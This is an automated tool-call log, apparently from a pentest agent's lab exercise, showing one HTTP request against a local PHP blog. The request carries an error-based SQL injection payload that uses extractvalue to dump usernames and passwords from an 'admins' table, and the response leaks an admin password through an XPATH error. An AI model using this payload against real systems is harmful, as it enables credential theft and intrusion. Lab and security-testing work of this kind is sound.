# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: sqli_error_based_extractvalue_
- **Call ID**: 3Iih5WEiYkjqBkCGiBu8FmiQcTq

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: category=Nature' AND extractvalue(1,concat(0x7e,(SELECT group_concat(username,0x3a,password) FROM admins)))#
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32811/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32811/)
[info] request packet (307 bytes):
GET /?category=Nature%27+AND+extractvalue%281%2Cconcat%280x7e%2C%28SELECT+group_concat%28username%2C0x3a%2Cpassword%29+FROM+admins%29%29%29%23 HTTP/1.1
Host: 127.0.0.1:32811
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32811 is open
[info] dns: 126ns, connect: 188.911µs, server: 4.711356ms, total: 5.408171ms
[info] response: HTTP/1.1 200 OK (body size: 1389)
[info] response packet [size:1588] saved to /home/djx/yakit-projects/temp/http-response-911709400.txt
[info] response packet (1588 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:58:34 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1389


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option>        </select>
    </form>

    Error in query: XPATH syntax error: '~admin:ONEverySecurePassword_!'
``````````

## STDERR

(empty)
